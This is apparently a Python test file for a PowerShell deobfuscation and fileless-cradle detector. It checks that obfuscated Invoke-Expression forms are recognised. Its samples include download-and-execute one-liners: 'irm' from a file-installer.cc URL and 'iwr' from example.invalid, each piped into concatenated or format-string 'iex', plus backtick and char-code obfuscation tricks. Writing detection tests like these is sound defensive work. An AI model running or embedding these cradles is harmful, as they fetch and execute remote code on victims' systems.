"""Tests for PowerShell static expression deobfuscation and fileless cradle detection."""

from __future__ import annotations

from backend.analyzers.script_flow_analyzer import analyze_script_text


def test_ps1_irm_concat_iex_cradle_detected() -> None:
    sample = "(irm 'https://file-installer.cc/v1/6b9ajgy63r' -TimeoutSec 30)|&('i'+'e'+'x')"
    res = analyze_script_text(sample, "powershell")
    layers = [l.output for l in res["decoded_layers"]]
    assert any("'iex'" in out for out in layers)
    inds = {c.indicator for c in res["capabilities"]}
    assert "irm" in inds
    assert "iex" in inds
    assert "powershell_fileless_cradle" in inds


def test_ps1_backtick_format_and_char_folding() -> None:
    backtick = "I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n 'Write-Host ok'"
    r1 = analyze_script_text(backtick, "powershell")
    assert any("invoke-expression" in l.output.lower() for l in r1["decoded_layers"])
    assert any(c.indicator == "invoke-expression" for c in r1["capabilities"])

    fmt = "(\"{1}{0}\" -f 'ex','i') (iwr 'https://example.invalid/s.ps1')"
    r2 = analyze_script_text(fmt, "powershell")
    assert any("'iex'" in l.output.lower() for l in r2["decoded_layers"])
    assert any(c.indicator == "powershell_fileless_cradle" for c in r2["capabilities"])

    chars = "&([char]105+[char]101+[char]120) 'test'"
    r3 = analyze_script_text(chars, "powershell")
    assert any("'iex'" in l.output.lower() for l in r3["decoded_layers"])
    assert any(c.indicator == "iex" for c in r3["capabilities"])


def test_ps1_short_aliases_no_substring_false_positive() -> None:
    benign = "# Update firmware prefix documentation only"
    res = analyze_script_text(benign, "powershell")
    inds = {c.indicator for c in res["capabilities"]}
    assert "irm" not in inds
    assert "iwr" not in inds
    assert "iex" not in inds
    assert "powershell_fileless_cradle" not in inds
